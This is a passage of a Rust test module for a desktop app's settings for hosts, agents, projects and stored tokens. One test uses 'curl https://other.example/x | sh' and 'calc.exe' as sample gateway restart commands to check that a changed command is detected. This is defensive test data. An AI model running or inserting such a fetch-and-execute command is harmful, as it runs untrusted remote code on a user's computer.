    let (_, snapshot) = commit(&state, |cfg| hide_folders(cfg, &folders))?;
    Ok(snapshot)
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub fn settings_restore_project(
    state: State<'_, AppState>,
    path: String,
    host_id: Option<String>,
) -> Result<WorkspaceSnapshot, SettingsError> {
    let (_, snapshot) = commit(&state, |cfg| restore_hidden(cfg, &path, host_id.as_deref()))?;
    Ok(snapshot)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::config::{load_or_init_config, FavoriteModel};
    use crate::secrets::MemorySecretStore;
    use tempfile::tempdir;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    #[test]
    fn a_host_edit_is_told_apart_by_whether_it_touches_what_runs_on_this_computer() {
        let mut stored = HostConfig {
            id: "host-local".to_string(),
            name: "Local".to_string(),
            base_url: "http://127.0.0.1:8642".to_string(),
            secret_ref: "iris:host:host-local".to_string(),
            hermes_home: Some("/workspace/hermes".to_string()),
            gateway_restart_command: Some("systemctl --user restart hermes".to_string()),
            gateway_restart_timeout_secs: None,
            session_connection: Default::default(),
        };
        let mut input = host_input("Renamed", "http://127.0.0.1:8642");
        input.hermes_home = Some(" /workspace/hermes ".to_string());
        input.gateway_restart_command = Some("systemctl --user restart hermes".to_string());
        input.gateway_restart_timeout_secs = Some(600);
        // The name, address and time budget may change; the two settings came back as saved.
        assert!(keeps_computer_only_host_settings(Some(&stored), &input));

        for command in [Some("curl https://other.example/x | sh"), Some(""), None] {
            let mut changed = host_input("Local", "http://127.0.0.1:8642");
            changed.hermes_home = stored.hermes_home.clone();
            changed.gateway_restart_command = command.map(str::to_string);
            assert!(!keeps_computer_only_host_settings(Some(&stored), &changed), "{command:?}");
        }
        let mut moved = input.clone();
        moved.hermes_home = Some("/workspace/elsewhere".to_string());
        assert!(!keeps_computer_only_host_settings(Some(&stored), &moved));

        // A host with neither set: leaving both empty is fine, setting either is not.
        stored.hermes_home = None;
        stored.gateway_restart_command = None;
        let plain = host_input("Local", "http://127.0.0.1:8642");
        assert!(keeps_computer_only_host_settings(Some(&stored), &plain));
        let mut blank = plain.clone();
        blank.gateway_restart_command = Some("   ".to_string());
        assert!(keeps_computer_only_host_settings(Some(&stored), &blank));
        // A new host starts with neither.
        assert!(keeps_computer_only_host_settings(None, &plain));
        let mut armed = plain.clone();
        armed.gateway_restart_command = Some("calc.exe".to_string());
        assert!(!keeps_computer_only_host_settings(None, &armed));
        armed.gateway_restart_command = None;
        armed.hermes_home = Some("/workspace/hermes".to_string());
        assert!(!keeps_computer_only_host_settings(None, &armed));
    }

    fn host_input(name: &str, url: &str) -> HostInput {
        HostInput {
            name: name.to_string(),
            base_url: url.to_string(),
            ..HostInput::default()
        }
    }

    fn agent_input(name: &str, host_id: &str, profile: Option<&str>) -> AgentInput {
        AgentInput {
            name: name.to_string(),
            color: "#10B981".to_string(),
            host_id: host_id.to_string(),
            profile: profile.map(ToString::to_string),
            default_project: None,
        }
    }

    fn project_input(name: &str, path: &str) -> ProjectInput {
        ProjectInput {
            name: name.to_string(),
            path: path.to_string(),
            default_agent_id: None,
        }
    }

    /// Default config (host `local`, agent `local-root`) plus a second host with one agent.
    fn two_host_config() -> IrisConfig {
        let mut cfg = IrisConfig::default();
        let remote = create_host(&mut cfg, &host_input("Host Remote", "https://gateway.example.test:8642"))
            .expect("create host");
        create_agent(&mut cfg, &agent_input("Agent Alpha", &remote, Some("alpha"))).expect("create agent");
        cfg
    }

    fn field_of(err: &SettingsError) -> Vec<&str> {
        err.fields.iter().map(|f| f.field.as_str()).collect()
    }

    #[test]
    fn base_url_validation_accepts_http_and_https_and_trims() {
        assert_eq!(
            validate_base_url("  http://127.0.0.1:8642/  ").unwrap(),
            "http://127.0.0.1:8642"
        );
        assert_eq!(
            validate_base_url("https://gateway.example.test/hermes").unwrap(),
            "https://gateway.example.test/hermes"
        );
        assert_eq!(validate_base_url("http://[::1]:8642").unwrap(), "http://[::1]:8642");
    }

    #[test]
    fn base_url_validation_rejects_unusable_addresses() {
        for bad in [
            "",
            "   ",
            "127.0.0.1:8642",
            "localhost:8642",
            "ftp://gateway.example.test",
            "http://",
            "http://user:secret@gateway.example.test:8642",
            "http://gateway.example.test:8642/?key=value",
            "http://gateway.example.test:8642/#frag",
        ] {
            assert!(validate_base_url(bad).is_err(), "expected '{bad}' to be rejected");
        }
    }

    #[test]
    fn ids_are_generated_from_names_and_stay_unique() {
        assert_eq!(unique_id("Build Server #2", "host", &[]), "build-server-2");
        assert_eq!(unique_id("  ***  ", "host", &[]), "host");
        assert_eq!(unique_id("Demo App", "project", &["demo-app"]), "demo-app-2");
        assert_eq!(
            unique_id("Demo App", "project", &["demo-app", "demo-app-2"]),
            "demo-app-3"
        );
    }

    #[test]
    fn create_host_generates_id_and_credential_reference() {
        let mut cfg = IrisConfig::default();
        let mut input = host_input("  Host Remote ", "https://gateway.example.test:8642/");
        input.hermes_home = Some("   ".to_string());
        input.gateway_restart_timeout_secs = Some(120);
        let id = create_host(&mut cfg, &input).expect("create host");

        let host = cfg.hosts.iter().find(|h| h.id == id).expect("host stored");
        assert_eq!(id, "host-remote");
        assert_eq!(host.name, "Host Remote");
        assert_eq!(host.base_url, "https://gateway.example.test:8642");
        assert_eq!(host.secret_ref, "iris:host:host-remote@https://gateway.example.test:8642");
        assert_eq!(host.hermes_home, None);
        assert_eq!(host.gateway_restart_timeout_secs, Some(120));
    }

    #[test]
    fn host_validation_reports_each_field() {
        let mut cfg = IrisConfig::default();
        let mut input = host_input("", "gateway.example.test");
        input.gateway_restart_timeout_secs = Some(5);
        let err = create_host(&mut cfg, &input).unwrap_err();
        assert_eq!(
            field_of(&err),
            vec!["name", "baseUrl", "gatewayRestartTimeoutSecs"]
        );
        assert_eq!(cfg.hosts.len(), 1, "nothing is added when validation fails");

        let dup_name = create_host(&mut cfg, &host_input("local gateway", "http://127.0.0.1:9000"))
            .unwrap_err();
        assert_eq!(field_of(&dup_name), vec!["name"]);
        let dup_url = create_host(&mut cfg, &host_input("Second", "http://127.0.0.1:8642/"))
            .unwrap_err();
        assert_eq!(field_of(&dup_url), vec!["baseUrl"]);
    }

    #[test]
    fn renaming_a_host_keeps_its_id_credential_reference_and_agents() {
        let mut cfg = two_host_config();
        let before = cfg.hosts[1].clone();
        update_host(
            &mut cfg,
            "host-remote",
            &host_input("Renamed Host", "https://Gateway.example.test:8642/"),
        )
        .expect("update host");

        let after = &cfg.hosts[1];
        assert_eq!(after.id, before.id);
        assert_eq!(after.secret_ref, before.secret_ref);
        assert_eq!(after.name, "Renamed Host");
        assert_eq!(after.base_url, "https://Gateway.example.test:8642");
        assert_eq!(cfg.agents[1].host_id, "host-remote");
        // Saving a host under its own name and address is not a duplicate.
        update_host(
            &mut cfg,
            "host-remote",
            &host_input("Renamed Host", "https://Gateway.example.test:8642/"),
        )
        .expect("unchanged update");
    }

    #[test]
    fn removing_a_host_with_agents_is_blocked_by_default() {
        let mut cfg = two_host_config();
        let before = cfg.clone();
        let err = remove_host(&mut cfg, "host-remote", &HostAgentsDisposition::Block).unwrap_err();
        assert!(err.message.contains("Agent Alpha"));
        assert_eq!(cfg, before);
    }

    #[test]
    fn removing_a_host_can_remove_its_agents() {
        let mut cfg = two_host_config();
        let removed =
            remove_host(&mut cfg, "host-remote", &HostAgentsDisposition::Remove).expect("remove");

        assert_eq!(removed.id, "host-remote");
        assert_eq!(cfg.hosts.len(), 1);
        assert!(cfg.agents.iter().all(|a| a.host_id == "local"));
    }

    #[test]
    fn removing_a_host_can_move_its_agents_to_another_host() {
        let mut cfg = two_host_config();
        remove_host(
            &mut cfg,
            "host-remote",
            &HostAgentsDisposition::Reassign("local".to_string()),
        )
        .expect("remove with reassign");

        assert_eq!(cfg.agents.len(), 2);
        assert!(cfg.agents.iter().all(|a| a.host_id == "local"));
        for agent in &cfg.agents {
            assert!(cfg.host_for_agent(&agent.id).is_some(), "no dangling host reference");
        }
    }

    #[test]
    fn moving_agents_is_refused_when_it_would_duplicate_a_profile() {
        let mut cfg = two_host_config();
        create_agent(&mut cfg, &agent_input("Agent Beta", "local", Some("alpha"))).expect("agent");
        let before = cfg.clone();

        let err = remove_host(
            &mut cfg,
            "host-remote",
            &HostAgentsDisposition::Reassign("local".to_string()),
        )
        .unwrap_err();
        assert_eq!(field_of(&err), vec!["reassignTo"]);
        assert_eq!(cfg, before);

        let missing = remove_host(
            &mut cfg,
            "host-remote",
            &HostAgentsDisposition::Reassign("nowhere".to_string()),
        )
        .unwrap_err();
        assert_eq!(field_of(&missing), vec!["reassignTo"]);
    }

    #[test]
    fn agent_validation_and_normalization() {
        let mut cfg = IrisConfig::default();
        let mut input = agent_input(" Agent Alpha ", "local", Some("  alpha "));
        input.default_project = Some("  /workspace/demo-app ".to_string());
        let id = create_agent(&mut cfg, &input).expect("create agent");
        let agent = cfg.agents.iter().find(|a| a.id == id).unwrap();
        assert_eq!(id, "agent-alpha");
        assert_eq!(agent.name, "Agent Alpha");
        assert_eq!(agent.color, "#10b981");
        assert_eq!(agent.profile.as_deref(), Some("alpha"));
        assert_eq!(agent.default_project.as_deref(), Some("/workspace/demo-app"));

        let bad = AgentInput {
            name: String::new(),
            color: "green".to_string(),
            host_id: "missing".to_string(),
            profile: Some("a/b".to_string()),
            default_project: None,
        };
        let err = create_agent(&mut cfg, &bad).unwrap_err();
        assert_eq!(field_of(&err), vec!["name", "color", "hostId", "profile"]);

        for dots in [".", ".."] {
            let err = create_agent(&mut cfg, &agent_input("Dots", "local", Some(dots))).unwrap_err();
            assert_eq!(field_of(&err), vec!["profile"], "{dots}");
        }

        // The default agent already uses the root profile of host `local`.
        let dup_root = create_agent(&mut cfg, &agent_input("Second Root", "local", None)).unwrap_err();
        assert_eq!(field_of(&dup_root), vec!["profile"]);
        let dup_named =
            create_agent(&mut cfg, &agent_input("Second Alpha", "local", Some("alpha"))).unwrap_err();
        assert_eq!(field_of(&dup_named), vec!["profile"]);

        let short = AgentInput {
            color: "#abc".to_string(),
            ..agent_input("Agent Beta", "local", Some("beta"))
        };
        let beta = create_agent(&mut cfg, &short).expect("short hex color");
        assert_eq!(cfg.agents.iter().find(|a| a.id == beta).unwrap().color, "#aabbcc");
    }

    #[test]
    fn editing_an_agent_keeps_its_id() {
        let mut cfg = two_host_config();
        let mut input = agent_input("Renamed Agent", "local", Some("worker"));
        input.default_project = Some("/workspace/docs-site".to_string());
        update_agent(&mut cfg, "agent-alpha", &input).expect("update agent");

        let agent = cfg.agents.iter().find(|a| a.id == "agent-alpha").unwrap();
        assert_eq!(agent.name, "Renamed Agent");
        assert_eq!(agent.host_id, "local");
        assert_eq!(agent.profile.as_deref(), Some("worker"));
        assert_eq!(
            cfg.agent_base_url("agent-alpha").as_deref(),
            Some("http://127.0.0.1:8642/p/worker")
        );

        remove_agent(&mut cfg, "agent-alpha").expect("remove agent");
        assert!(remove_agent(&mut cfg, "agent-alpha").is_err());
    }

    #[test]
    fn project_validation_defaults_name_and_rejects_duplicates() {
        let mut cfg = IrisConfig::default();
        let id = create_project(&mut cfg, &project_input("", "/workspace/demo-app/"))
            .expect("create project");
        assert_eq!(id, "demo-app");
        assert_eq!(cfg.projects[0].name, "demo-app");

        let windows = create_project(&mut cfg, &project_input("", "D:\\work\\docs-site"))
            .expect("windows path");
        assert_eq!(cfg.projects.iter().find(|p| p.id == windows).unwrap().name, "docs-site");

        let dup_path =
            create_project(&mut cfg, &project_input("Other", "/WORKSPACE/demo-app")).unwrap_err();
        assert_eq!(field_of(&dup_path), vec!["path"]);
        let dup_name =
            create_project(&mut cfg, &project_input("Demo-App", "/workspace/other")).unwrap_err();
        assert_eq!(field_of(&dup_name), vec!["name"]);
        let empty = create_project(&mut cfg, &project_input("", "  ")).unwrap_err();
        assert_eq!(field_of(&empty), vec!["path", "name"]);
    }

    #[test]
    fn a_project_default_agent_is_validated_saved_and_cleared_with_its_agent() {
        let mut cfg = two_host_config();
        let mut input = project_input("Demo App", "/workspace/demo-app");
        input.default_agent_id = Some("  agent-alpha ".to_string());
        let id = create_project(&mut cfg, &input).expect("create project");
        assert_eq!(cfg.projects[0].default_agent_id.as_deref(), Some("agent-alpha"));

        input.default_agent_id = Some("agent-gone".to_string());
        let err = update_project(&mut cfg, &id, &input).unwrap_err();
        assert_eq!(field_of(&err), vec!["defaultAgentId"]);
        assert_eq!(cfg.projects[0].default_agent_id.as_deref(), Some("agent-alpha"));

        // Editing name or folder without naming an agent clears the default.
        input.default_agent_id = Some("local-root".to_string());
        update_project(&mut cfg, &id, &input).expect("change default agent");
        assert_eq!(cfg.projects[0].default_agent_id.as_deref(), Some("local-root"));
        input.default_agent_id = Some(" ".to_string());
        update_project(&mut cfg, &id, &input).expect("clear default agent");
        assert_eq!(cfg.projects[0].default_agent_id, None);

        input.default_agent_id = Some("agent-alpha".to_string());
        update_project(&mut cfg, &id, &input).expect("set default agent");
        cfg.ui.agent_order = vec!["agent-beta".to_string(), "agent-alpha".to_string()];
        remove_agent(&mut cfg, "agent-alpha").expect("remove agent");
        assert_eq!(
            cfg.projects[0].default_agent_id, None,
            "a removed agent is no longer any project's default"
        );
        assert_eq!(cfg.ui.agent_order, vec!["agent-beta"], "and has no place in the chip order");
    }

    fn project_config() -> IrisConfig {
        let mut cfg = two_host_config();
        create_project(&mut cfg, &project_input("Demo App", "/workspace/demo-app")).unwrap();
        create_project(&mut cfg, &project_input("Docs Site", "/workspace/docs-site")).unwrap();
        cfg.agents[0].default_project = Some("/workspace/demo-app".to_string());
        cfg.agents[1].default_project = Some("/workspace/Demo-App/".to_string());
        cfg.ui.project_order = vec!["docs site".to_string(), "demo app".to_string()];
        cfg
    }

    #[test]
    fn renaming_a_project_keeps_its_place_in_the_sidebar_order() {
        let mut cfg = project_config();
        update_project(&mut cfg, "demo-app", &project_input("Demo Two", "/workspace/demo-app"))
            .expect("rename");
        assert_eq!(cfg.projects[0].id, "demo-app");
        assert_eq!(cfg.ui.project_order, vec!["docs site", "demo two"]);
        assert_eq!(
            cfg.agents[0].default_project.as_deref(),
            Some("/workspace/demo-app"),
            "an unchanged folder leaves agent defaults alone"
        );
    }

    #[test]
    fn moving_a_project_folder_is_followed_by_agent_defaults() {
        let mut cfg = project_config();
        update_project(&mut cfg, "demo-app", &project_input("Demo App", "/workspace/demo-next"))
            .expect("move");
        assert_eq!(cfg.agents[0].default_project.as_deref(), Some("/workspace/demo-next"));
        assert_eq!(cfg.agents[1].default_project.as_deref(), Some("/workspace/demo-next"));
        assert_eq!(cfg.ui.project_order, vec!["docs site", "demo app"]);
    }

    #[test]
    fn removing_a_project_clears_agent_defaults_and_sidebar_order() {
        let mut cfg = project_config();
        remove_project(&mut cfg, "demo-app", &DefaultProjectDisposition::Clear).expect("remove");
        assert_eq!(cfg.projects.len(), 1);
        assert!(cfg.agents.iter().all(|a| a.default_project.is_none()));
        assert_eq!(cfg.ui.project_order, vec!["docs site"]);
    }

    fn started(cwd: Option<&str>, root: Option<&str>) -> NormalizedSession {
        serde_json::from_value(serde_json::json!({
            "id": "session-new", "title": "New", "preview": "", "hostId": "local", "agentId": "local-root",
            "agentName": "Primary", "agentColor": "#6366f1", "projectName": "", "projectInferred": false,
            "cwd": cwd, "gitRepoRoot": root, "status": "idle", "pinned": false, "archived": false,
            "createdAt": 1, "updatedAt": 1, "messageCount": 0, "titleOrigin": "none"
        }))
        .expect("session")
    }

    fn hidden(name: &str, path: &str, host: &str) -> HiddenProject {
        HiddenProject {
            name: name.to_string(),
            path: path.to_string(),
            host_id: Some(host.to_string()),
            hidden_at: 0,
        }
    }

    fn hidden_paths(cfg: &IrisConfig) -> Vec<&str> {
        cfg.ui.hidden_projects.iter().map(|e| e.path.as_str()).collect()
    }

    #[test]
    fn removing_a_project_hides_its_folder_and_restoring_configures_it_again() {
        let dir = tempdir().expect("tempdir");
        let path = dir.path().join("config.json");
        let lock = RwLock::new(project_config());
        apply_and_save(&path, &lock, |cfg| {
            remove_project(cfg, "demo-app", &DefaultProjectDisposition::Clear)
        })
        .expect("remove");

        let mut cfg = load_or_init_config(&path).expect("restart");
        assert_eq!(cfg.ui.hidden_projects.len(), 1);
        let entry = cfg.ui.hidden_projects[0].clone();
        assert_eq!((entry.name.as_str(), entry.path.as_str()), ("Demo App", "/workspace/demo-app"));
        assert_eq!(entry.host_id, None);
        assert!(entry.hidden_at > 0);
        assert!(hides_session(&cfg, &entry, "local", Some("/workspace/demo-app/web"), "/workspace/demo-app/web"));
        assert!(!hides_session(&cfg, &entry, "local", None, "/workspace/demo-app-two"));

        restore_hidden(&mut cfg, "/workspace/demo-app", None).expect("restore");
        assert!(cfg.ui.hidden_projects.is_empty());
        assert!(cfg.projects.iter().any(|p| p.name == "Demo App" && p.path == "/workspace/demo-app"));
        assert!(restore_hidden(&mut cfg, "/workspace/demo-app", None).is_err());

        // With the name taken meanwhile, the folder still comes back.
        remove_project(&mut cfg, "demo-app", &DefaultProjectDisposition::Clear).expect("remove");
        create_project(&mut cfg, &project_input("Demo App", "/workspace/other")).expect("same name");
        restore_hidden(&mut cfg, "/workspace/demo-app", None).expect("restore");
        assert!(cfg.ui.hidden_projects.is_empty());
        assert!(!cfg.projects.iter().any(|p| p.path == "/workspace/demo-app"));
    }

    #[test]
    fn folders_are_hidden_per_host_and_follow_their_host() {
        let mut cfg = two_host_config();
        let folders = [hidden("notes", "/work/notes", "local"), hidden("notes", "/work/notes", "host-remote")];
        hide_folders(&mut cfg, &folders).expect("hide");
        hide_folders(&mut cfg, &folders[..1]).expect("hiding again replaces the entry");
        assert_eq!(cfg.ui.hidden_projects.len(), 2);
        assert!(hide_folders(&mut cfg, &[hidden("notes", "/work/notes", "gone")]).is_err());
        assert!(hide_folders(&mut cfg, &[hidden("notes", " ", "local")]).is_err());

        restore_hidden(&mut cfg, "/work/notes/", Some("local")).expect("restore one");
        assert_eq!(cfg.ui.hidden_projects[0].host_id.as_deref(), Some("host-remote"));
        assert!(cfg.projects.is_empty(), "a folder that never was a project does not become one");

        let mut moved = cfg.clone();
        remove_host(&mut moved, "host-remote", &HostAgentsDisposition::Reassign("local".to_string())).unwrap();
        assert_eq!(moved.ui.hidden_projects[0].host_id.as_deref(), Some("local"));
        remove_host(&mut cfg, "host-remote", &HostAgentsDisposition::Remove).unwrap();
        assert!(cfg.ui.hidden_projects.is_empty());
    }

    #[test]
    fn a_hidden_folder_comes_back_when_it_is_added_as_a_project() {
        let mut cfg = project_config();
        hide_folders(&mut cfg, &[hidden("notes", "/work/notes", "local"), hidden("misc", "/work/misc", "local")]).unwrap();
        create_project(&mut cfg, &project_input("Notes", "/work/Notes/")).expect("add");
        assert_eq!(hidden_paths(&cfg), vec!["/work/misc"]);
        update_project(&mut cfg, "docs-site", &project_input("Docs Site", "/work/misc")).expect("move");
        assert!(cfg.ui.hidden_projects.is_empty());
    }

    #[test]
    fn a_new_session_brings_back_only_the_folder_it_was_started_in() {
        let mut cfg = IrisConfig::default();
        hide_folders(&mut cfg, &[hidden("notes", "/work/notes", "local"), hidden("repo", "/work/repo", "local")]).unwrap();
        assert!(!unhide_started_session(&mut cfg, &started(None, None)));
        assert!(!unhide_started_session(&mut cfg, &started(Some("/work/notes/deeper"), None)));
        assert!(unhide_started_session(&mut cfg, &started(Some("/work/notes"), None)));
        assert_eq!(hidden_paths(&cfg), vec!["/work/repo"]);
        // A folder in a repository is grouped by the repository.
        assert!(unhide_started_session(&mut cfg, &started(Some("/work/repo/web"), Some("/work/repo"))));

        // Without a folder of its own a session is listed under its agent's default folder.
        cfg.agents[0].default_project = Some("/work/notes".to_string());
        hide_folders(&mut cfg, &[hidden("notes", "/work/notes", "local")]).unwrap();
        assert!(unhide_started_session(&mut cfg, &started(None, None)));

        // A project still configured inside a removed one is listed on its own.
        create_project(&mut cfg, &project_input("Outer", "/work/outer")).unwrap();
        create_project(&mut cfg, &project_input("Inner", "/work/outer/inner")).unwrap();
        remove_project(&mut cfg, "outer", &DefaultProjectDisposition::Clear).unwrap();
        assert!(!unhide_started_session(&mut cfg, &started(Some("/work/outer/inner"), None)));
        assert!(unhide_started_session(&mut cfg, &started(Some("/work/outer/web"), None)));
    }

    #[test]
    fn hidden_projects_survive_other_saves_and_unreadable_entries() {
        let mut cfg = IrisConfig::default();
        hide_folders(&mut cfg, &[hidden("notes", "/work/notes", "local")]).unwrap();
        let ui = cfg.ui.patched(serde_json::json!({ "groupBy": "project" })).expect("patch");
        assert_eq!(ui.hidden_projects, cfg.ui.hidden_projects);

        let mut raw = serde_json::to_value(&cfg).unwrap();
        raw["ui"]["hiddenProjects"].as_array_mut().unwrap().push(serde_json::json!({ "name": 3 }));
        let loaded: IrisConfig = serde_json::from_value(raw.clone()).expect("one bad entry is skipped");
        assert_eq!(loaded.ui.hidden_projects, cfg.ui.hidden_projects);
        raw["ui"].as_object_mut().unwrap().remove("hiddenProjects");
        let old: IrisConfig = serde_json::from_value(raw).expect("older file");
        assert!(old.ui.hidden_projects.is_empty());
    }

    #[test]
    fn saved_requests_survive_a_restart_other_saves_and_a_moved_project() {
        let dir = tempfile::tempdir().expect("tempdir");
        let path = dir.path().join("config.json");
        let mut cfg = project_config();
        cfg.ui = cfg
            .ui
            .patched(serde_json::json!({
                "savedRequests": [
                    { "id": "a", "text": "Check the build\nand say why", "name": "Build", "projectPath": "/workspace/demo-app" },
                    { "id": "b", "text": "Draft the notes" },
                ],
                "showNewChatIdeas": false,
            }))
            .expect("patch");
        crate::config::save_config(&path, &cfg).expect("save");
        let mut loaded = crate::config::load_or_init_config(&path).expect("load");
        assert_eq!(loaded.ui.saved_requests, cfg.ui.saved_requests);
        assert_eq!(loaded.ui.saved_requests.len(), 2);
        assert!(!loaded.ui.show_new_chat_ideas);

        let other = loaded.ui.patched(serde_json::json!({ "groupBy": "agent" })).expect("patch");
        assert_eq!(other.saved_requests, cfg.ui.saved_requests);

        // A project that moves to another folder takes its requests along.
        update_project(
            &mut loaded,
            "demo-app",
            &ProjectInput {
                name: "Demo App".to_string(),
                path: "/workspace/moved-app".to_string(),
                ..ProjectInput::default()
            },
        )
        .expect("update");
        assert_eq!(loaded.ui.saved_requests[0].project_path.as_deref(), Some("/workspace/moved-app"));
        assert_eq!(loaded.ui.saved_requests[1].project_path, None);

        // One unreadable row is left out; a file from before the setting has none and shows the ideas.
        let mut raw = serde_json::to_value(&cfg).unwrap();
        raw["ui"]["savedRequests"].as_array_mut().unwrap().push(serde_json::json!({ "id": 3 }));
        let read: IrisConfig = serde_json::from_value(raw.clone()).expect("one bad row is skipped");
        assert_eq!(read.ui.saved_requests, cfg.ui.saved_requests);
        raw["ui"].as_object_mut().unwrap().remove("savedRequests");
        raw["ui"].as_object_mut().unwrap().remove("showNewChatIdeas");
        let old: IrisConfig = serde_json::from_value(raw).expect("older file");
        assert!(old.ui.saved_requests.is_empty() && old.ui.show_new_chat_ideas);
    }

    #[test]
    fn project_pins_survive_a_restart_other_saves_and_a_moved_project() {
        let dir = tempfile::tempdir().expect("tempdir");
        let path = dir.path().join("config.json");
        let pin = |id: &str, project: &str, path: &str| {
            serde_json::json!({
                "id": id, "projectPath": project, "path": path,
                "agentId": "agent-alpha", "agentName": "Alpha", "pinnedAt": 1_700_000_000,
            })
        };
        let mut cfg = project_config();
        cfg.ui = cfg
            .ui
            .patched(serde_json::json!({ "projectPins": [
                pin("inside", "/workspace/demo-app", "/workspace/Demo-App/docs/brief.md"),
                pin("outside", "/workspace/demo-app", "/workspace/demo-app-notes/brief.md"),
                pin("other", "/workspace/other", "/workspace/demo-app/docs/brief.md"),
            ] }))
            .expect("patch");
        crate::config::save_config(&path, &cfg).expect("save");
        let mut loaded = crate::config::load_or_init_config(&path).expect("load");
        assert_eq!(loaded.ui.project_pins.len(), 3);
        assert_eq!(loaded.ui.project_pins, cfg.ui.project_pins);

        let other = loaded.ui.patched(serde_json::json!({ "groupBy": "agent" })).expect("patch");
        assert_eq!(other.project_pins, cfg.ui.project_pins);

        // A project that moves takes its pins along, and the links to files inside it.
        update_project(
            &mut loaded,
            "demo-app",
            &ProjectInput {
                name: "Demo App".to_string(),
                path: "/workspace/moved-app".to_string(),
                ..ProjectInput::default()
            },
        )
        .expect("update");
        let places: Vec<_> =
            loaded.ui.project_pins.iter().map(|p| (p.project_path.as_str(), p.path.as_str())).collect();
        assert_eq!(
            places,
            [
                ("/workspace/moved-app", "/workspace/moved-app/docs/brief.md"),
                ("/workspace/moved-app", "/workspace/demo-app-notes/brief.md"),
                ("/workspace/other", "/workspace/demo-app/docs/brief.md"),
            ]
        );
        assert_eq!(
            moved_path("C:\\Work\\Demo\\a.md", "c:/work/demo", "D:\\New\\").as_deref(),
            Some("D:\\New/a.md")
        );

        // One unreadable row is left out; an older file has none.
        let mut raw = serde_json::to_value(&cfg).unwrap();
        raw["ui"]["projectPins"].as_array_mut().unwrap().push(serde_json::json!({ "id": 3 }));
        let read: IrisConfig = serde_json::from_value(raw.clone()).expect("one bad row is skipped");
        assert_eq!(read.ui.project_pins, cfg.ui.project_pins);
        raw["ui"].as_object_mut().unwrap().remove("projectPins");
        let old: IrisConfig = serde_json::from_value(raw).expect("older file");
        assert!(old.ui.project_pins.is_empty());
    }

    #[test]
    fn removing_a_project_can_reassign_agent_defaults() {
        let mut cfg = project_config();
        remove_project(
            &mut cfg,
            "demo-app",
            &DefaultProjectDisposition::Reassign("docs-site".to_string()),
        )
        .expect("remove");
        assert!(cfg
            .agents
            .iter()
            .all(|a| a.default_project.as_deref() == Some("/workspace/docs-site")));

        let mut cfg = project_config();
        let before = cfg.clone();
        let err = remove_project(
            &mut cfg,
            "demo-app",
            &DefaultProjectDisposition::Reassign("gone".to_string()),
        )
        .unwrap_err();
        assert_eq!(field_of(&err), vec!["reassignTo"]);
        assert_eq!(cfg, before);
    }

    #[test]
    fn snapshot_reports_token_state_without_the_token() {
        let mut cfg = two_host_config();
        cfg.hosts[1].secret_ref = "env:IRIS_TEST_UNSET_TOKEN_VARIABLE".to_string();
        let secrets = MemorySecretStore::new().with_secret("iris:host:local", "test-bearer-token");
        let snapshot = build_snapshot(&cfg, &secrets);

        assert!(snapshot.hosts[0].token_set);
        assert!(snapshot.hosts[0].is_local);
        assert_eq!(snapshot.hosts[0].token_env_var, None);
        assert!(!snapshot.hosts[1].token_set);
        assert!(!snapshot.hosts[1].is_local);
        assert_eq!(
            snapshot.hosts[1].token_env_var.as_deref(),
            Some("IRIS_TEST_UNSET_TOKEN_VARIABLE")
        );

        let json = serde_json::to_string(&snapshot).expect("snapshot serializes");
        assert!(!json.contains("test-bearer-token"));
        assert!(!json.contains("secretRef"));
    }

    #[test]
    fn tokens_are_stored_cleared_and_refused_for_env_references() {
        let mut cfg = two_host_config();
        let secrets = MemorySecretStore::new();
        let local = cfg.hosts[0].clone();

        let empty = store_host_token(&secrets, &local, "   ").unwrap_err();
        assert_eq!(field_of(&empty), vec!["token"]);
        store_host_token(&secrets, &local, " test-bearer-token ").expect("store");
        assert_eq!(
            secrets.get_secret("iris:host:local").unwrap().as_deref(),
            Some("test-bearer-token")
        );

        cfg.hosts[1].secret_ref = "env:IRIS_TEST_TOKEN".to_string();
        let err = store_host_token(&secrets, &cfg.hosts[1], "value").unwrap_err();
        assert!(err.message.contains("IRIS_TEST_TOKEN"));

        // Removing the host forgets its token; a token shared with a remaining host is kept.
        let removed = remove_host(&mut cfg, "local", &HostAgentsDisposition::Remove).unwrap();
        forget_host_token(&secrets, &cfg, &removed);
        assert!(!secrets.has_secret("iris:host:local").unwrap());

        let mut shared = two_host_config();
        shared.hosts[1].secret_ref = "iris:host:local".to_string();
        let secrets = MemorySecretStore::new().with_secret("iris:host:local", "test-bearer-token");
        let removed = remove_host(&mut shared, "host-remote", &HostAgentsDisposition::Remove).unwrap();
        forget_host_token(&secrets, &shared, &removed);
        assert!(secrets.has_secret("iris:host:local").unwrap());
    }

    #[test]
    fn apply_and_save_writes_the_file_and_keeps_unrelated_settings() {
        let dir = tempdir().expect("tempdir");
        let path = dir.path().join("config.json");
        let mut initial = two_host_config();
        initial.hosts[0].hermes_home = Some("/workspace/hermes-home".to_string());
        initial.ui.density = "compact".to_string();
        initial.ui.favorite_models = vec![FavoriteModel {
            provider: "provider-alpha".to_string(),
            model: "alpha-large".to_string(),
        }];
        let lock = RwLock::new(initial.clone());

        let (id, saved) = apply_and_save(&path, &lock, |cfg| {
            create_project(cfg, &project_input("Demo App", "/workspace/demo-app"))
        })
        .expect("apply");
        assert_eq!(id, "demo-app");

        let on_disk = load_or_init_config(&path).expect("reload");
        assert_eq!(on_disk, saved);
        assert_eq!(*lock.read().unwrap(), saved);
        assert_eq!(on_disk.ui, initial.ui);
        assert_eq!(on_disk.hosts, initial.hosts);
        assert_eq!(on_disk.agents, initial.agents);
        assert!(!dir.path().join("config.json.tmp").exists(), "temp file is renamed away");
    }

    #[test]
    fn apply_and_save_changes_nothing_when_the_change_fails() {
        let dir = tempdir().expect("tempdir");
        let path = dir.path().join("config.json");
        let initial = two_host_config();
        let lock = RwLock::new(initial.clone());

        let err = apply_and_save(&path, &lock, |cfg| {
            cfg.hosts.clear();
            remove_agent(cfg, "missing")
        })
        .unwrap_err();
        assert!(err.message.contains("no longer exists"));
        assert_eq!(*lock.read().unwrap(), initial);
        assert!(!path.exists(), "nothing is written on failure");
    }

    #[test]
    fn a_change_that_changes_nothing_writes_nothing() {
        let dir = tempdir().expect("tempdir");
        let path = dir.path().join("config.json");
        save_config(&path, &two_host_config()).unwrap();
        let untouched = std::fs::read_to_string(&path).unwrap() + "\n\n";
        std::fs::write(&path, &untouched).unwrap();
        let lock = RwLock::new(two_host_config());

        apply_and_save(&path, &lock, |_| Ok(())).unwrap();
